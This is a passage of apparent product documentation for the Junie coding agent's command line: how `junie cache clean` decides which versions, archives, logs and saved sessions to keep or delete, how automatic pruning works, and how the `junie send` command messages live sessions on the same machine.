- **Pending updates**: versions referenced by pending update manifests.
- **Recently used versions**: versions used within the last `cacheRecentVersionDays` days (14 by default, 5 on the `nightly` update channel), recorded by `.last-used` in either version directory. A recent marker in either location protects both matching directories. The keep reason reads `used within last <N> days`.

Interactive and ACP sessions of managed, auto-updating builds mark the running bundled assets as used through `.last-used` once at startup. They also mark the installed version when the executable belongs to the managed `versions` directory. Headless runs and other builds, such as Homebrew, npm, IDE-bundled, or auto-update-disabled builds, do not write the marker.

Manual cleanup can remove old bundled assets even without a managed installation, provided the configured managed data path is separate from Junie home and passes the cache-root safety checks. If `JUNIE_DATA` equals `JUNIE_HOME`, version cleanup is skipped because installed builds and bundled assets can share the same directory. Installed-build candidates require a verified `current` pointer. If an existing managed installation's current version cannot be determined safely, or pending manifests cannot be read, versions are kept rather than guessed to be unused.

### Update archives

Under `JUNIE_DATA/updates`, cleanup considers recognized, completed `junie-*.zip` and `junie-*.jar` archives only when they are strictly older than `cacheUpdateDays` and are not referenced by pending update manifests.

The cache command preserves `.download` files, unknown artifacts, and in-progress downloads. Stale `.download` files are handled separately by the updater, not by cache cleanup.

If `JUNIE_UPDATES_DIR` points outside the expected managed `JUNIE_DATA/updates` directory, both installation and bundled version cleanup are skipped. This does not make an external download directory eligible for deletion.

When installed builds, update archives, and bundled assets are skipped, the output names the reason, for example `JUNIE_DATA equals JUNIE_HOME`, an overlapping or symlinked managed data root, an update directory other than `JUNIE_DATA/updates`, or a log root outside Junie home. If only Junie home itself is a symbolic link or not a directory, a separate message reports that bundled assets were skipped.

### Logs

Under `JUNIE_HOME/logs`, cleanup recognizes these PID-bearing file patterns and their rotated copies ending in `.1.gz` through `.5.gz`:

- `log-<yyyy-MM-dd_HHmmss>-pid-<pid>.log`.
- `llm-streaming-<yyyy-MM-dd_HHmmss>-pid-<pid>.log`.

A recognized log is eligible only when it is strictly older than `cacheLogDays` and its PID is no longer alive. Active logs, unknown files, `gateway.log`, `upgrade.log`, and ACP wire logs are kept.

### Saved sessions

Session cleanup is opt-in through `junie cache clean --sessions` or `cacheAutoPruneSessions`. Changing `cacheSessionDays` alone never enables it.

A saved session is eligible only when all of these conditions hold:

- It is indexed in `JUNIE_HOME/sessions/index.jsonl`.
- Its index entry has `updatedAt` greater than `0` and strictly less than the cutoff set by `cacheSessionDays`.
- Its persisted `summary.json` lifecycle is `COMPLETED`, `FAILED`, or `CANCELED`.
- Its directory and contents have no symlinks or unsafe contents.
- It is not open in any running Junie process: no live session latch under `JUNIE_HOME/processes` names it, and it is not open in the process that runs automatic pruning.

Open sessions are reported as `open in a running Junie process; skipped`, also in a dry run. Right before deleting, cleanup checks again under the session index lock and skips a session that was opened in the meantime. If the session index is busy, session cleanup is skipped. Recent, running, open, unfinished, unindexed, unknown, and unsafe sessions are left untouched.

Deletion removes the saved session's history, events, state, and task-bound data, including retained terminal output. Without an external backup, this data cannot be recovered and the session cannot be resumed. Use `junie cache clean --dry-run --sessions` to inspect candidates before choosing to delete them.

## Automatic pruning

Automatic pruning runs only in interactive and ACP sessions of managed, auto-updating builds. It does not run implicitly in headless runs or other subcommands. It deletes saved sessions only when `cacheAutoPruneSessions` is `true`; in that case, after a due cache prune, it applies the same session eligibility rules as `junie cache clean --sessions`.

- **Initial check**: five minutes after startup.
- **Later checks**: every hour, with additional jitter of up to six minutes.
- **Shared throttle**: `JUNIE_HOME/cache-last-prune` limits automatic pruning to once per 24 hours across processes sharing that home directory. The marker is updated even when an automatic run fails.
- **Disable background pruning**: set `cacheAutoPrune` to `false`; `junie cache clean` still works.

Automatic pruning uses the same eligibility and protection rules as ordinary manual cleanup. Errors and invalid-setting warnings are logged.

## Safety and troubleshooting

Manual and automatic cache cleanup share `JUNIE_HOME/cache.lock` to prevent concurrent cache deletion. If the lock is held, cache deletion is skipped with a message. Explicit `--sessions` cleanup uses a separate session index lock and can still proceed.

Cleanup preserves unknown artifacts, symlinked roots, and unsafe links that escape the expected directories. Overlapping roots cause cleanup to skip unsafe work rather than risk deleting unrelated data. Unreadable pending manifests and an unverified managed current version also prevent version deletion.

Live executable and live session protection for versions is checked when cleanup starts. A long-unused version launched at the same moment its directory is being deleted may not be protected. Recently used versions have the additional `cacheRecentVersionDays` protection described above.

Bundled assets of a build that does not write `.last-used` and does not run from a managed `versions` directory are kept only while they are within `cacheKeepVersions` or another protection rule applies, such as an open session. Cleanup started by another Junie process can therefore remove them while that build is still running without an open session, which can make its built-in skills and agents unavailable until it restarts. The startup marker is not refreshed; a process that runs longer than `cacheRecentVersionDays` stays protected while it has an open session or its executable is detected as live.

A failed deletion can leave partial directory contents. Inspect the errors and run `junie cache` for the full inventory of what remains, including protection reasons, or `junie cache clean --dry-run` for remaining candidates.

#### Live session messaging

# Live session messaging (`junie send`)

`junie send` is enabled in this Junie build. Use it from the terminal tool to send a prompt to another live Junie session on the same machine, wait for the turn to complete, and read its reply.

## Command

```shell
junie send <session> "<message>" [--output-format text|json]
printf '%s\n' "<message>" | junie send <session> [--output-format text|json]
```

- `<session>`: a session ID (such as `session-261130-171652-jcdh`) or a `junie://sessions/<session_id>` link from `/link` or session history.
- `<message>`: non-blank prompt text. Omit the positional argument to pipe multi-line or quote-heavy prompts via `stdin`.
- `--output-format text` (default): prints the reply text to `stdout` and exits `0` when `status` is `COMPLETED`; prints the error reason to `stderr` and exits `1` otherwise. CLI startup log lines (`Junie build ...: log file: ...`) go to `stderr`.
- `--output-format json`: prints a JSON object `{"status":"...","sessionId":"...","response":"...","taskName":"...","transcriptPath":"..."}` (`taskName` and `transcriptPath` omitted when absent) to `stdout`; exits `0` on `COMPLETED` and `1` otherwise.
- Junie Home resolution is automatic (`JUNIE_HOME`, `-Djunie.home`, then `~/.junie`), so you do not need to query `JUNIE_HOME` before running `junie send`.

## Behavior and statuses

- `COMPLETED`: the turn finished and `response` contains the assistant's reply from that turn.
- `BUSY`: the target session is already running a turn or has queued messages. `junie send` fails immediately without queuing or interrupting the active turn; retry after it finishes or report that it is busy.
- `SESSION_NOT_RUNNING`: no running Junie process has `<session>` open. `junie send` never resumes a closed session; `response` (and `transcriptPath` in JSON) points to the saved `transcript.md` when present.
- `REJECTED`: the target process does not accept session messages (for example, a build without live session messaging or a headless process without an inbox), `<session>` is open in multiple running Junie processes, or the session is in multi-channel `Chat` mode.
- `CANCELED`: the turn was canceled in the target session.
- `FAILED`: the turn failed, the target process exited before finishing, or an I/O error occurred.

Execution and sandbox rules:

- The receiving session runs the message as a real prompt in its own project directory, conversation context, mode, and Brave/allowlist permission settings, with interactive `ask_user` prompts disabled for that turn.
- Turns that run builds, tests, or edits can take several minutes; pass an appropriate timeout to the terminal tool rather than assuming an instant reply.
- Sandboxed shell commands are denied read and write access to `<junieHome>/processes`, so a session with sandbox mode enabled cannot run `junie send` or inspect `processes/`. If sandbox mode blocks access, state that limitation directly instead of retrying.

## Checking live sessions

Live session latches and message inboxes live under `<junieHome>/processes/` (`${JUNIE_HOME:-~/.junie}/processes` in Bash, or `$(if ($env:JUNIE_HOME) { $env:JUNIE_HOME } else { "$HOME\.junie" })\processes` in PowerShell - avoid `printenv JUNIE_HOME`, which exits `1` when unset):

- Latch file: `<pid>-<sanitizedSessionId>-<nonce>.json` (ignore `.tmp` files), containing JSON `{"pid":...,"sessionId":"...","projectPath":"...","startedAt":...,"version":"..."}`. A latch is live only while `<pid>` is a running OS process (`kill -0 <pid>` on macOS/Linux, `Get-Process -Id <pid>` on Windows).
- Message inbox: `inbox-<pid>/` directory next to the latch. A session can receive `junie send` messages when a running `<pid>` holds its latch and `inbox-<pid>/` exists.
- When the user identifies a session by task, topic, or project instead of an ID, inspect live latches in `processes/` (`projectPath` and `sessionId`) and use `session-history` (`<junieHome>/sessions/index.jsonl` and `session_metadata.json`) to match the right `sessionId`.

## Workflow

1. **User has not specified what message to send** (for example, *"Can you send a message to `junie://sessions/<id>`?"*): never invent or send a placeholder prompt, because `junie send` starts a real turn in that session. When not sandboxed, check `<junieHome>/processes/` first to verify whether `<id>` has a live `<pid>` latch and `inbox-<pid>/`:
   - If live and accepting messages, confirm that `junie send` is ready for that open session and ask what message to send.
   - If not running (or missing `inbox-<pid>/`), report right away that the session is not open in a message-capable Junie process and offer to read its saved `transcript.md` instead.
2. **User specifies what to ask or send**: run `junie send` directly (no separate pre-check needed, because `junie send` verifies liveness and inbox support itself). Make the message self-contained; for status checks or read-only questions, include `"Do not modify any files; no changes needed."` so a target session in Code mode stays read-only.
